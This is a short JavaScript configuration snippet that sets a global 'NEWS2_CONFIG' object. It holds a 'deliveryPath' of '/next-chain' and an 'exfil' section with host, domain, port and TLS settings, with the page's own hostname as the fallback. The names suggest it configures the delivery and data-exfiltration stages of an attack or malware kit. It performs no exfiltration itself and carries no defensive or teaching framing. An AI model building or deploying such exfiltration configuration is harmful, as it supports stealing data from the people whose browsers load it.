(function () {
  var configured = "[HOST_PLACEHOLDER]";
  var host = configured && configured.indexOf("PLACEHOLDER") < 0 ? configured : "";
  try {
    if (!host) host = location.hostname || "localhost";
  } catch (e) { host = host || "localhost"; }
  var tls = false;
  try { tls = location.protocol === "https:"; } catch (e2) {}
  var port = tls ? 443 : 80;
  try {
    if (location.port) port = parseInt(location.port, 10) || port;
  } catch (e3) {}
  window.NEWS2_CONFIG = {
    deliveryPath: "/next-chain",
    exfil: {
      host: host,
      domain: host,
      http_port: port,
      https_port: port,
      tls: tls,
      prefer_https: tls,
    },
  };
})();
